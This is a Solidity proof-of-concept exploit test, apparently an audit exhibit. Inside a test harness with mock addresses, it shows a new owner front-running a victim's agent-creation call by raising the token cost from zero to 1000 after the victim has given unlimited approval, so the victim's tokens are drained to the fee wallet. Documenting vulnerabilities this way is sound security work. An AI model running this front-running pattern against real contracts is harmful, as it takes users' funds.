// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9109_L10b1_r2 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    uint256 constant HIGH_COST = 1000e18;

    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);
        // The harm: victim is debited the full raised cost despite observing cost == 0.
        _impact("victim_loss_amount", HIGH_COST);
        _impact("excess_charge_over_observed_cost", HIGH_COST);

        // Owner enables the payment token and sets the create-agent cost to zero.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 0);

        // Victim has funds and gives the normal unlimited approval.
        mockToken.mint(victim, HIGH_COST);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Privileged cost setter takes ownership, then raises the cost before the victim's call.
        blueprint.transferOwnership(attacker);
        vm.prank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), HIGH_COST);
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), HIGH_COST);

        uint256 beforeBal = mockToken.balanceOf(victim);
        bytes32 pid = keccak256("project-l02");

        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, HIGH_COST, "victim was not charged the raised cost");
        assertEq(mockToken.balanceOf(FEE_WALLET), HIGH_COST, "fee wallet did not receive the raised cost");
    }
}

